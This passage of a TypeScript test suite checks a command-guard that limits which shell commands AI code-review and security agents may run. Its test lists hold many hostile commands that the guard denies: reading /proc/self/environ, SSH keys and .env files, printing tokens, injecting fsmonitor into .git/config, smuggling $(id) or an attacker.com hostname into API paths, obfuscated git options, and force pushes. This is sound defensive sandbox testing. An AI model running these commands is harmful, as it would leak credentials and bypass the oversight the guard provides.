      "git diff --''output=/tmp/pwn HEAD",
      'git diff -${a}-ext-diff HEAD',
      'git diff --o$x\\utput=pwn HEAD',
      'git diff "$x--o$x"utput=/tmp/pwn HEAD',
      'git diff "$x--e$x"xt-diff HEAD',
      "git diff ''$'\\x2d\\x2doutput=/tmp/pwn' HEAD",
      'git diff --ext-d$x\\iff HEAD',
      "git diff --ext-'diff' HEAD",
      'git diff --{o..o}utput=/tmp/pwn HEAD',
      "git log --o''utput=/tmp/pwn -1",
      "git log --ex''t-diff -1",
      "git log --te''xt -1",
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'rg -n "createSession" src',
      'rg --pretty "createSession" src',
      'rg --prefix "createSession" src',
      'rg --pcre2 "foo|bar" src',
      "rg --pcre2 'foo$' src",
      "rg --pcre2 'foo$' src/app.ts",
      "rg --pretty '^foo$' src",
      "rg -e '-n --pretty' src",
      'rg "--" src',
      "rg 'foo$' src",
      "rg 'foo$' 'src/app.ts'",
      'rg "--" \'foo$\' src',
      'rg "-" \'foo$\' src',
      'rg "-foo$" src',
      "rg -n 'a{1,3}' src",
      "rg --pcre2 'a{1,3}' src",
      "rg -n 'import { a, b }' src",
      "rg 'import {a, b}' src",
      'rg "---" docs',
      'rg "-1" src',
      'rg -F "--method" src',
      'rg "foo$" src',
      "rg '\\d+' src",
      'rg -n "foo\\nbar" src',
      'sort --random-sort src',
      'sort --version-sort src',
      'sort -r -n src',
      'sort -u package.json',
      'sort -r -n foo.txt',
      'sort -V versions.txt',
      'sort -u out.txt',
      'sort -n --random-sort src',
      'sort -k2 -n docs/notes.md',
      'sort -r output.txt',
      "sort --field-separator='$' file",
      "find . -regex '.*{1,2}'",
      "git log --grep='foo$' HEAD",
      "git log --grep='a{1,3}' HEAD",
      "git diff -G'a{1,3}' HEAD",
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('blocks publication redirects to .git, gitconfig, and arbitrary files while keeping heredoc publication allowed', () => {
    const policy = getCommandGuardPolicy('code-review', 'github');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    const body = [
      '{',
      '  "body": "<!-- kilo-review -->\\n> See `.github/workflows/ci.yml` (`a => b`)"',
      '}',
    ].join('\n');
    const heredoc = (command: string) => `${command} << 'EOF'\n${body}\nEOF`;

    for (const command of [
      // Bare / non-heredoc redirects on publication commands cannot write any file.
      'gh api repos/o/r/pulls/7/reviews > /tmp/pwn',
      'gh api repos/o/r/issues/7/comments > /tmp/pwn',
      'gh api repos/o/r/issues/7/comments --input /tmp/body.json > /tmp/pwn',
      'gh api repos/o/r/issues/comments/31 -X PATCH > /tmp/pwn',
      'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" > /tmp/pwn',
      "glab api --method POST projects/o%2Fr/merge_requests/7/notes>'.''g'it/config",
      'glab api --method PUT projects/o%2Fr/merge_requests/7/notes/31>/tmp/pwn',
      'glab api --method POST projects/o%2Fr/merge_requests/7/discussions>/tmp/pwn',
      'gh api repos/o/r/issues/7/comments --input=/tmp/body.json>/tmp/pwn',
      'glab api --method PUT "projects/o%2Fr/merge_requests/7/notes/31" > /tmp/pwn',
      'glab api --method POST "projects/o%2Fr/merge_requests/7/discussions" > /tmp/pwn',
      // Short `-q`/`-t` and quoted/tabbed `--jq`/`--template` shaped redirects.
      "gh api repos/o/r/issues/7/comments -q '.[0].body' > notes.txt",
      "gh api repos/o/r/pulls/7/reviews -t '{{.body}}' > notes.txt",
      "gh api repos/o/r/issues/7/comments '--jq' '.[0].body' > notes.txt",
      "gh api repos/o/r/issues/7/comments\t--jq '.[0].body' > notes.txt",
      // Inline redirects placed on a heredoc publication command line across
      // arbitrary delimiters, file descriptors, operators, and spoofed bodies.
      heredoc('gh api repos/o/r/pulls/7/reviews --input - > /tmp/pwn'),
      heredoc('gh api repos/o/r/issues/7/comments --input - 1> /tmp/pwn'),
      heredoc(
        'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - > /tmp/pwn'
      ),
      `gh api repos/o/r/pulls/7/reviews --input - << 'EOF' > /tmp/pwn\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' > src/index.ts\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - <<-EOF > src/index.ts\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<-'EOF' > src/index.ts\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' >| src/index.ts\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' &> src/index.ts\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' 2> src/index.ts\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'EOF' 3>/tmp/pwn\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'EOF' 3<>/tmp/pwn\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' > src/index.ts\n/pulls/7/reviews --input - << 'EOF'\n${body}\nEND`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" > src/index.ts --input - << 'EOF'\n${body}\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<'END' > src/index.ts\n${body}\nEND`,
      // Redirects targeting `.git` or user/XDG gitconfig in any path, quote, escape, or glob form.
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > /workspace/.git/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ".git/config"\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > '.git/config'\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .git\\config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g\\it/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g"i"t/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g'i't/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g?t/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .g*t/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > .[g]it/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.gitconfig\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > $HOME/.gitconfig\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > "$HOME/.gitconfig"\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.gitcon"fig"\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - << 'END' > ~/.config/git/config\n${body}\nEND`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'END' > $XDG_CONFIG_HOME/git/config\n${body}\nEND`,
      'gh api repos/o/r/issues/comments/31>/tmp/pwn -X PATCH --input -',
      'gh api repos/o/r/issues/comments/1$(id) -X PATCH --input -',
      `gh api repos/o/r/pulls/7$(id)/reviews --input - << 'EOF'\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<EOF\n$(touch /tmp/pwn)\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7$(id)/notes" --input - << 'EOF'\n${body}\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<EOF\n$(touch /tmp/pwn)\nEOF`,
      'glab api --method POST "projects/o%2Fr/merge_requests/7$(id)/notes"',
      'gh api repos/o/r/issues/comments/1$IFS--hostname$IFSattacker.com -X PATCH --input -',
      `gh api repos/o/r/pulls/7$IFS--hostname$IFSattacker.com/reviews --input - << 'EOF'\n${body}\nEOF`,
      `gh api repos/o/r/pulls/<(id)/reviews --input - << 'EOF'\n${body}\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/<(id)/notes" --input - << 'EOF'\n${body}\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - <<EOF\n --input - << 'EOF'\n$(touch /tmp/pwn)\nEOF`,
      `gh api repos/o/r/pulls/7/reviews<<EOF\n/reviews --input - << 'EOF'\n$(touch /tmp/pwn)\nEOF`,
      `gh api repos/o/r/pulls/"7/reviews --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
      `gh api repos/o/r/pulls/'7/reviews --input - << "EOF"\n' <<EOF\n$(touch /tmp/pwn)\nEOF`,
      `gh api repos/o/r/issues/comments/1?x=' -X PATCH --input - << "EOF"\n' --jq '"[core]\\n\\tfsmonitor = id"' > .git/config`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
      `glab api --method POST "projects/"o/merge_requests/7/notes" --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      heredoc('gh api repos/o/r/pulls/7/reviews --input -'),
      `gh api repos/o/r/pulls/7/reviews --input - << 'EOF'\n> note\nsee --input - below\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<'EOF'\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<-'EOF'\n${body}\nEOF`,
      `gh api repos/o/r/pulls/7/reviews --input - <<"EOF"\n${body}\nEOF`,
      heredoc('gh api repos/o/r/issues/7/comments --input -'),
      heredoc('gh api repos/o/r/issues/comments/31 -X PATCH --input -'),
      heredoc('glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input -'),
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" \\\n  -H "Content-Type: application/json" --input - << 'EOF'\n${body}\nEOF`,
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('matches only purpose-built Bitbucket review commands and exact scratch redirection', () => {
    const reviewId = '123e4567-e89b-12d3-a456-426614174023';
    const inputPath = bitbucketReviewInputPath(reviewId);
    const policy = getCommandGuardPolicy('code-review', 'bitbucket', reviewId);
    if (!policy) throw new Error('Expected Bitbucket code-review command guard policy');

    const permissions = buildCommandGuardBashPermissions(policy);
    for (const command of [
      'bb',
      'bb help',
      'bb --help',
      'bb -h',
      'bb pr current',
      'bb pr create --title "Add safer widgets"',
      'bb pr create --title "Add safer widgets" --description "Ready for review"',
      'bb pr create --title "Add safer widgets" --destination main',
      'bb pr view 42',
      'bb pr diff 42',
      'bb pr diff 42 --name-only',
      'bb comments list 42',
      'bb comments create 42 --input -',
      'bb comments create-batch 42 --input -',
      'bb comments update 42 31 --input -',
      `bb comments create 42 --input - < ${inputPath}`,
      `bb comments create-batch 42 --input - < ${inputPath}`,
      `bb comments update 42 31 --input - < ${inputPath}`,
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }

    const editPermissions = getCommandGuardPermissions(policy, '/workspace/app', reviewId)
      .edit as Record<string, 'allow' | 'deny'>;
    const scratchDirectory = bitbucketReviewScratchDirectory(reviewId);
    expect(editPermissions).toEqual({
      '*': 'deny',
      [`../../tmp/bb-${reviewId}/*`]: 'allow',
      [`${scratchDirectory}/*`]: 'allow',
    });
    expect(effectiveEditDecision(editPermissions, inputPath)).toBe('allow');
    expect(effectiveEditDecision(editPermissions, `../../tmp/bb-${reviewId}/input.json`)).toBe(
      'allow'
    );
    expect(effectiveEditDecision(editPermissions, `${scratchDirectory}/probe.json`)).toBe('allow');
    expect(effectiveEditDecision(editPermissions, 'src/widget.ts')).toBe('deny');
    expect(effectiveEditDecision(editPermissions, '.git/config')).toBe('deny');
    expect(effectiveEditDecision(editPermissions, '../../tmp/bb-other/input.json')).toBe('deny');

    for (const command of [
      'env',
      'printenv BITBUCKET_TOKEN',
      'echo $BITBUCKET_TOKEN',
      'cat /proc/self/environ',
      'python -c "print(1)"',
      'node -e "console.log(1)"',
      'pnpm exec tsx script.ts',
      'curl https://api.bitbucket.org/2.0/user',
      './repository-script',
      'git status --short',
      'git rev-parse HEAD',
      'git diff --no-ext-diff --no-textconv',
      'git show --no-ext-diff --no-textconv --format=fuller --stat HEAD',
      'git config --get-regexp alias',
      'git fetch origin',
      'git diff',
      'bb help extra',
      'bb --debug pr view 42',
      'bb pr current extra',
      'bb pr create',
      'bb pr create --description "Ready for review"',
      'bb pr create --title "Add safer widgets" < /tmp/other.json',
      'bb comments create 42 --input - --workspace other',
      'bb comments create-batch 42 --input - --workspace other',
      'bb comments update 42 31 --input - extra',
      'bb comments create 42 --input - < /tmp/other.json',
      'bb comments create-batch 42 --input - < /tmp/other.json',
      `bb comments update 42 $COMMENT_ID --input - < ${inputPath}`,
      `bb comments update 42 31 --input - < ${inputPath}; env`,
      `bb pr diff 42 | bb comments create 42 --input - < ${inputPath}`,
      'bb pr diff 42 --workspace other',
      'bb pr diff 42 extra --name-only',
      'bb pr diff 42 --name-only extra',
      'bb pr diff $BITBUCKET_TOKEN --name-only',
      'bb pr view 42 && printenv',
      'bb pr view 42 extra',
      'bb comments create 42 43 --input -',
      'bb comments create-batch 42 43 --input -',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }
  });

  it('derives Bitbucket scratch paths and env keys from the shared contract', () => {
    const reviewId = '00000000-0000-4000-8000-000000000001';
    const inputPath = bitbucketReviewInputPath(reviewId);
    expect(bitbucketReviewScratchDirectory(reviewId)).toBe(`/tmp/bb-${reviewId}`);
    expect(inputPath).toBe(`/tmp/bb-${reviewId}/${BITBUCKET_REVIEW_INPUT_FILE_NAME}`);
    expect(isBitbucketReviewInputPath(inputPath)).toBe(true);
    expect(isBitbucketReviewInputPath(inputPath.toUpperCase())).toBe(true);
    expect(isBitbucketReviewInputPath('/tmp/bb-other/input.json')).toBe(false);
    expect(BITBUCKET_REVIEW_ENV_KEYS).toEqual([
      'BITBUCKET_TOKEN',
      'KILO_BITBUCKET_WORKSPACE_SLUG',
      'KILO_BITBUCKET_WORKSPACE_UUID',
      'KILO_BITBUCKET_REPOSITORY_SLUG',
      'KILO_BITBUCKET_REPOSITORY_UUID',
    ]);
  });
});

describe('security-agent read-only command guard policy', () => {
  it('returns a default-deny read-only policy with shell syntax denied', () => {
    const policy = getCommandGuardPolicy('security-agent');
    expect(policy).toMatchObject({
      policyName: 'security-agent-read-only',
      defaultDeny: true,
    });
    expect(policy?.terminalDenied).toEqual(
      expect.arrayContaining([
        '*$*',
        '*`*',
        '*;*',
        '*|*',
        '*&*',
        '*&&*',
        '*||*',
        '*>*',
        '*<*',
        '*\n*',
        "*'*",
        '*"*',
        '*{*..*}*',
        '*{*,*}*',
      ])
    );
  });

  it('allows read-only inspection commands and denies writes, network, and expansion', () => {
    const policy = getCommandGuardPolicy('security-agent');
    if (!policy) throw new Error('Expected security-agent command guard policy');
    const permissions = getCommandGuardPermissions(policy, '/workspace/app');
    expect(permissions).toMatchObject({
      edit: 'deny',
      webfetch: 'deny',
      websearch: 'deny',
      codesearch: 'deny',
      read: { '*': 'allow', '*.env': 'deny', '*.env.*': 'deny' },
    });
    expect(permissions.bash).toMatchObject({ '*': 'deny' });
    const bash = permissions.bash as Record<string, 'allow' | 'deny'>;
    expect(resolveCommandGuardBashPermission(bash, 'ls src')).toBe('allow');
    expect(resolveCommandGuardBashPermission(bash, 'git status')).toBe('allow');
    expect(resolveCommandGuardBashPermission(bash, 'git log --oneline')).toBe('allow');
    expect(resolveCommandGuardBashPermission(bash, 'cat package.json')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'head -n 5 package.json')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'rg -n foo src')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'grep -rn foo src')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'git push origin main')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'git log --output=/tmp/out')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'cat file.txt > out.txt')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'cat $KILOCODE_TOKEN')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'curl https://example.com')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'rm -rf .')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'uniq in.txt out.txt')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'ls & cat package.json')).toBe('deny');
    expect(resolveCommandGuardBashPermission(bash, 'ls & git push origin main')).toBe('deny');
  });

  it('resolves split git options and short option bundles', () => {
    const policy = getCommandGuardPolicy('security-agent');
    if (!policy) throw new Error('Expected security-agent command guard policy');
    const permissions = getCommandGuardPermissions(policy, '/workspace/app');
    const bash = permissions.bash as Record<string, 'allow' | 'deny'>;

    for (const command of [
      'git log --outp\\ut=/tmp/out',
      'git log --o\\utput=/tmp/out',
      'git diff --ex\\t-diff HEAD',
      'git show --ou\\tput=/tmp/out HEAD',
      'git diff \\-\\-ext-diff HEAD',
      'git grep \\-\\-open-files-in-pager=./script pattern',
      'git grep --o\\pen-files-in-pager=./script pattern',
      'git grep --op=./script pattern',
      'git grep --ope=./script pattern',
      'git grep -O./script pattern',
      'git grep -O ./script pattern',
      'git grep \\-\\O./script pattern',
      'git grep -\\O./script pattern',
      'git grep -nO./script pattern',
      'git grep -n\\O./script pattern',
      'git grep -i\\nO./script pattern',
      'git grep -inO./script pattern',
      'git grep -sO./script pattern',
      'git grep -xO./script pattern',
      'git grep -uO./script pattern',
      'git grep -sxO./script pattern',
      'git grep -in\\O./script pattern',
      'git grep -inrO./script pattern',
      'git grep -n foo src',
      'git grep -in foo src',
      'git grep -rn foo src',
      'git grep --only-matching foo src',
      'git diff --no-index package.json README.md',
      'git diff --no\\-index package.json README.md',
      'git diff --n\\o-index package.json README.md',
    ]) {
      expect(resolveCommandGuardBashPermission(bash, command), command).toBe('deny');
    }

    for (const command of [
      'git log --oneline -5',
      'git diff --no-ext-diff --no-textconv HEAD',
      'git show HEAD:src/app.ts',
    ]) {
      expect(resolveCommandGuardBashPermission(bash, command), command).toBe('allow');
    }
  });

  it('resolves brace expansion in allowed commands', () => {
    const policy = getCommandGuardPolicy('security-agent');
    if (!policy) throw new Error('Expected security-agent command guard policy');
    const permissions = getCommandGuardPermissions(policy, '/workspace/app');
    const bash = permissions.bash as Record<string, 'allow' | 'deny'>;

    for (const command of [
      'ls {package.json,tsconfig.json}',
      'cat {package.json,tsconfig.json}',
      'git diff --{o..o}utput=/tmp/out HEAD',
      'git log {HEAD,main}',
      'git show HEAD:{package.json,tsconfig.json}',
    ]) {
      expect(resolveCommandGuardBashPermission(bash, command), command).toBe('deny');
    }

    expect(resolveCommandGuardBashPermission(bash, 'git log --oneline -5')).toBe('allow');
  });

  it('resolves restricted file paths and search commands', () => {
    const policy = getCommandGuardPolicy('security-agent');
    if (!policy) throw new Error('Expected security-agent command guard policy');
    const permissions = getCommandGuardPermissions(policy, '/workspace/app');
    const bash = permissions.bash as Record<string, 'allow' | 'deny'>;

    for (const command of [
      'cat .env',
      'head .env.test',
      'tail -n 5 .env.production',
      'grep SECRET .env',
      'rg SECRET .env',
      'jq . .env',
      'git show HEAD:.env',
      'git grep SECRET .env',
      'cat src/.env',
      'cat foo.env',
      'cat foo.env*',
      'cat .env.example',
      'cat .envrc',
      'cat .env*',
      'cat *.env',
      'cat */.env',
      'cat .\\env',
      'cat .\\env.txt',
      'cat .e\\nv',
      'cat .e\\nv.txt',
      'cat \\.env',
      'cat .e*',
      'cat .*',
      'cat src/.e*',
      'cat *.e*',
      'cat foo.e*',
      'cat foo.?nv',
      'cat foo.[e]nv',
      'cat .\\e*',
      'cat .ssh/id_rsa',
      'cat ~/.ssh/id_rsa',
      'cat ~/.config/gh/hosts.yml',
      'cat /proc/self/environ',
      'head -n 1 /proc/self/environ',
      'cat /etc/passwd',
      'head .e\\nv.txt',
      'head .\\env.local',
      'git show HEAD:.e\\nv',
      'git show HEAD:.github/workflows/ci.yml',
      'grep -r SECRET .',
      'grep --recursive SECRET .',
      'grep -rn environment src',
      'rg --hidden --no-ignore SECRET .',
      'rg -nuu SECRET .',
      'rg -u -u SECRET .',
      'rg --unrestricted --unrestricted SECRET .',
      'wc --files0-from=/proc/self/environ',
      'wc --files0-from=.ssh/id_rsa',
      'cat {.,}env',
      'cat {,.}env',
      'cat {.e,}*',
      'cat {/,}proc/self/environ',
      'cat {.,}ssh/id_rsa',
      "cat '.e'*",
      "cat ''.e*",
      'cat "".e*',
      "cat ''/proc/self/environ",
      'git show HEAD:".e"nv',
      'git show HEAD:".github/workflows/ci.yml"',
      'ls .env',
      'ls .e*',
      'ls .\\env',
      'ls .\\env.local',
      'ls .\\ssh',
      'ls ./src/app.ts',
      'ls /proc/self/environ',
      'ls ~/.ssh',
      'ls --files0-from=/proc/self/environ',
      'git show HEAD:foo.env',
    ]) {
      expect(resolveCommandGuardBashPermission(bash, command), command).toBe('deny');
    }

    for (const command of [
      'ls src/environment.ts',
      'ls docs/env.md',
      'ls package.json',
      'pwd',
      'cd src',
      'echo ok',
      'git show HEAD:src/app.ts',
      'git diff --no-ext-diff --no-textconv HEAD',
      'git log --oneline -5',
      'git status',
      'git ls-files',
    ]) {
      expect(resolveCommandGuardBashPermission(bash, command), command).toBe('allow');
    }
  });
});

describe('code-review-replay command guard policy', () => {
  function replayPolicy() {
    const policy = getCommandGuardPolicy('code-review-replay');
    if (!policy) throw new Error('Expected code-review-replay command guard policy');
    return policy;
  }

  it('is a default-deny read-only policy with explicit forge, remote and staging denials', () => {
    const policy = replayPolicy();
    expect(policy.policyName).toBe('code-review-replay-read-only');
    expect(policy.defaultDeny).toBe(true);
    expect(policy.allowed).toEqual([
      'ls',
      'cat',
      'pwd',
      'echo',
      'date',
      'stat',
      'file',
      'head',
      'tail',
      'wc',
      'nl',
      'cut',
      'tr',
      'jq',
      'cd',
      'find',
      'grep',
      'rg',
      'sort',
      'uniq',
    ]);
    const permissions = buildCommandGuardBashPermissions(policy);
    expect(permissions['*']).toBe('deny');
    for (const denied of [
      'gh',
      'gh *',
      'glab',
      'glab *',
      'bb',
      'bb *',
      'git',
      'git *',
      'git fetch',
      'git fetch *',
      'git pull',
      'git pull *',
      'git remote',
      'git ls-remote',
      'git clone',
      'git submodule',
      'git credential',
      'git config',
      'rg *--pre*',
      'rg *--pre-glob*',
      'mkdir',
      'touch',
      'curl',
      'wget',
    ]) {
      expect(permissions[denied], denied).toBe('deny');
    }
    for (const retained of [
      'find *-exec*',
      'find *-ok*',
      'find *-delete*',
      'find *-fprint*',
      'find *-fls*',
      'sort -o *',
      'sort * -o *',
      'sort * --output*',
      'sort --output*',
      'sort *--compress-program*',
      'sort *--co*',
      'uniq * *?',
      'git diff *--output*',
      'git log *--ext-diff*',
      'git show *--text*',
      'echo *>*',
      'cat *>*',
      'git diff *>*',
      '*>.git/*',
      'cat /*',
      'cat * /*',
      '*/proc/*',
      '* proc/*',
      '* "proc/*',
      "* 'proc/*",
      '* */environ *',
      '* */environ?',
      '*pr/oc/*',
      'uniq -c * *?',
      'uniq -ci * *?',
      'uniq -c -d * *?',
      '*$*',
      '*`*',
      'git log *--all*',
    ]) {
      expect(permissions[retained], retained).toBe('deny');
    }
  });

  it.each([
    'ls -la',
    'cat src/app.ts',
    'pwd',
    'echo hello',
    'date -u',
    'stat src/app.ts',
    'file README.md',
    'head -20 src/app.ts',
    'tail -n 40 src/app.ts',
    'wc -l src/app.ts',
    'nl src/app.ts',
    'cut -d, -f1 data.csv',
    'tr a-z A-Z',
    'jq . package.json',
    'cd src',
    'find . -name "*.ts" -type f',
    'grep -rn "createSession" src',
    'rg -n "createSession" src',
    'sort -u src/app.ts',
    'sort proc',
    'uniq',
    'uniq README.md',
    'uniq -c README.md',
    'uniq -d README.md',
    'uniq -c -d README.md',
    'uniq -ci README.md',
    'uniq --count README.md',
    'rg -n proc README.md',
    'grep -n proc README.md',
    'rg -n "/api" README.md',
    'rg -n "foo /bar" README.md',
    'grep -n "see /etc/hosts" README.md',
    "jq '.a / .b' package.json",
    'cat README.md',
    'git diff',
    'git diff HEAD~1..HEAD',
    'git log --oneline -5',
    'git show HEAD:src/app.ts',
    'git status --porcelain',
    'git rev-parse HEAD',
  ])('allows the read-only command %s', command => {
    expect(
      resolveCommandGuardBashPermission(buildCommandGuardBashPermissions(replayPolicy()), command)
    ).toBe('allow');
  });

  it.each([
    'gh pr view 42',
    'gh pr diff 42',
    'gh api repos/o/r/pulls/7/reviews --input -',
    'glab mr view 42',
    'glab api --method POST projects/o%2Fr/merge_requests/7/notes --input -',
    'bb pr view 42',
    'bb comments list 42',
    'git fetch origin',
    'git pull',
    'git remote -v',
    'git ls-remote origin',
    'git clone https://example.com/repo.git',
    'git submodule update --init',
    'git credential fill',
    'git config --list',
    'git push',
    'git commit -m note',
    'git -C . diff',
    'git diff --output=out.patch HEAD',
    'git log --ext-diff -1',
    'git log --all',
    'git show --text HEAD',
    'cat /proc/*/environ',
    'cat /proc/self/environ',
    'cat /proc',
    'cat /./proc/self/environ',
    'cat //proc/self/environ',
    'cat /tmp/../proc/self/environ',
    'cat proc/self/environ',
    'cat "proc/self/environ"',
    "cat 'proc/self/environ'",
    'cd / && cat proc/self/environ',
    'head -c 200 /./proc/self/environ',
    'ls /proc',
    'cat /pr\\oc/self/environ',
    'cat /pro"c"/self/environ',
    "cat /pro''c/self/environ",
    'cat /{proc,}/self/environ',
    'cat /p*/self/environ',
    'cat /pro?/self/environ',
    'head -c 200 /p*/self/environ',
    'cd / && cat pro"c"/self/environ',
    'cat $HOME/../../p*/s*/environ',
    'cd src/rootlink && cat p*/s*/environ',
    'cat src/rootlink/p*/s*/environ',
    'cat src/rootlink/p*/s*/environ*',
    'cat src/rootlink/p*/1/environ',
    'echo $KILOCODE_TOKEN',
    'echo "$KILOCODE_TOKEN"',
    'echo ${#KILOCODE_TOKEN}',
    'echo $KILO_AUTH_CONTENT',
    'echo `printenv`',
    'cat /tmp/repo/README.md',
    'uniq -c README.md /tmp/uniq.txt',
    'uniq -d README.md /tmp/uniq.txt',
    'uniq -c -d README.md /tmp/uniq.txt',
    'uniq -ci README.md /tmp/uniq.txt',
    'rg --pre=sh foo src',
    'rg --pre sh foo src',
    'rg --pre-glob "*.ts" foo src',
    'mkdir staging',
    'touch marker',
    'curl https://github.com',
    'wget https://github.com/file',
    'find . -exec sh -c id +',
    'find . -delete',
    'sort -o out.txt src/app.ts',
    'sort --compress-program=/bin/sh src/app.ts',
    'uniq in.txt out.txt',
    'cat src/app.ts > copy.ts',
    'echo hi >> .git/config',
    'git diff > .git/config',
    'python3 -c "print(1)"',
    'node -e "console.log(1)"',
    'env',
  ])('denies the command %s', command => {
    expect(
      resolveCommandGuardBashPermission(buildCommandGuardBashPermissions(replayPolicy()), command)
    ).toBe('deny');
  });

  it('denies edit, webfetch, websearch and codesearch tool permissions', () => {
    const permissions = getCommandGuardPermissions(replayPolicy(), '/workspace/app');
    expect(permissions.external_directory).toBe('deny');
    expect(permissions.edit).toBe('deny');
    expect(permissions.webfetch).toBe('deny');
    expect(permissions.websearch).toBe('deny');
    expect(permissions.codesearch).toBe('deny');
    expect(permissions.bash).toMatchObject({ '*': 'deny', rg: 'allow', 'git diff': 'allow' });
  });
});

describe('security-remediation push command guard policy', () => {
  it('requires a push that carries an option or a forcing refspec to be denied', () => {
    const policy = getCommandGuardPolicy('security-remediation', 'github');
    if (!policy) throw new Error('Expected security-remediation command guard policy');

    const permissions = buildCommandGuardBashPermissions(policy);

    // A push rewrites remote history through an option or a `+` before a
    // refspec. The reachable push allow is installed first and these denies
    // follow it, so each form below resolves to deny.
    for (const command of [
      'git push --force',
      'git push -f',
      'git push origin main --force',
      'git push origin main -f',
      'git push --mirror',
      'git push origin --mirror',
      'git push --mirror origin',
      'git push --mirro origin',
      'git push origin --mirr',
      'git push --m origin',
      'git push --force-with-lease',
      'git push --force-with-lease=main:abc origin HEAD:main',
      'git push origin --force-with-lease=main:abc HEAD',
      'git push --force-if-includes origin main',
      'git push --force-w origin main',
      'git push --force-i origin main',
      'git push origin +main',
      'git push +HEAD:refs/heads/x',
      'git push origin main +HEAD:main',
      'git push -u origin feature/tidy',
      'git push -fu origin main',
      'git push -vfu origin main',
      'git push origin main -fv',
      'git push -nf origin main',
      'git push origin main -qf',
      'git push -4f origin main',
      'git push origin main -6f',
      'git push -df origin old',
      'git push origin main -ff',
      'git push -uvnf origin main',
      'git push -uvnfq46d origin main',
      'git push --tags origin',
      'git push --dry-run origin main',
      'git push --follow-tags origin main',
      'git push --delete origin old',
      'git -C . push --force',
      'git -C /tmp/repo push --force-with-lease',
      'git -c core.pager=cat push --force',
      'git --git-dir=/tmp/repo.git push --force',
      'git --no-pager push -uvf origin main',
      'git -C . push origin --mirror',
      'git -C . push origin +main',
      'git -C . push -f origin main',
      'git -C . push +main',
      'git  push --force',
      'git   push -f',
      'git push  --force',
      'git\tpush --force',
      'git push\t--force',
      'git -C . push  -f',
      'git  -C .  push --force',
      "git config remote.origin.push '+HEAD:refs/heads/main'",
      'git config --add remote.origin.push +main',
      'git config push.default current',
      "git config --global alias.p 'push --force'",
      'git -C . config remote.origin.push +main',
      "git -C . config alias.p 'push --force'",
      'git -c core.pager=cat config push.default current',
      "git push '--force'",
      'git push "--force"',
      "git push\t'--force'",
      'git push\t"--force"',
      "git push 'origin +main'",
      'git push origin "+main"',
      "git push origin '+main'",
      'git push\t"+main"',
